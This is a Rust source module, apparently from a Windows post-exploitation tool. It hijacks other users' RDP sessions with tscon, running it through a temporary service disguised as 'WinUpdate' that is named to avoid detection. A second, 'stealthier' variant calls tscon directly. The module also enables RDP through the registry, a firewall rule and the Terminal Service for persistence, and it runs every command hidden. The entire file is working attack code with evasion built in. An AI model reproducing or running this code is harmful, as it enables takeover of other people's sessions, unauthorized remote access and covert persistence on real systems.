use crate::utils::win32;

#[link(name = "kernel32")]
extern "system" {
    fn ProcessIdToSessionId(dwProcessId: u32, pSessionId: *mut u32) -> i32;
}

pub fn list_sessions() -> String {
    win32::run_hidden("query", &["session"])
        .unwrap_or_else(|| "Failed to query sessions".into())
}

/// Hijack an RDP session using the service creation technique
/// Requires SYSTEM privileges
pub fn hijack_rdp_session(target_session_id: u32) -> bool {
    if !win32::is_elevated() { return false; }
    
    let our_session = get_current_session_id();
    
    // Use a random service name to avoid detection
    let svc = format!("WinUpdate{}", rand::random::<u16>());
    let cmd = format!("cmd.exe /c tscon {} /dest:{}", target_session_id, our_session);

    let _ = win32::run_hidden("sc", &[
        "create", &svc,
        &format!("binpath= {}", cmd),
        "type=", "own",
        "start=", "demand",
    ]);
    
    let result = win32::run_hidden("sc", &["start", &svc]);
    std::thread::sleep(std::time::Duration::from_secs(2));
    let _ = win32::run_hidden("sc", &["delete", &svc]);
    
    result.is_some()
}

/// Alternative session hijack using WinStations API (stealthier)
pub fn hijack_winstation(target_session_id: u32) -> bool {
    if !win32::is_elevated() { return false; }
    
    // Use tscon directly if running as SYSTEM (no service needed)
    let our_session = get_current_session_id();
    let result = win32::run_hidden("tscon", &[
        &target_session_id.to_string(),
        &format!("/dest:{}", our_session),
    ]);
    
    result.is_some()
}

/// Enable RDP on the target machine (useful for persistence)
pub fn enable_rdp() -> bool {
    if !win32::is_elevated() { return false; }
    
    // Enable RDP via registry
    let _ = win32::run_hidden("reg", &[
        "add", "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server",
        "/v", "fDenyTSConnections", "/t", "REG_DWORD", "/d", "0", "/f",
    ]);
    
    // Enable firewall rule
    let _ = win32::run_hidden("netsh", &[
        "advfirewall", "firewall", "set", "rule",
        "group=Remote Desktop", "new", "enable=Yes",
    ]);
    
    // Start the TermService
    let _ = win32::run_hidden("sc", &["start", "TermService"]);
    
    true
}

fn get_current_session_id() -> u32 {
    unsafe {
        let mut sid = 0u32;
        ProcessIdToSessionId(std::process::id(), &mut sid);
        sid
    }
}
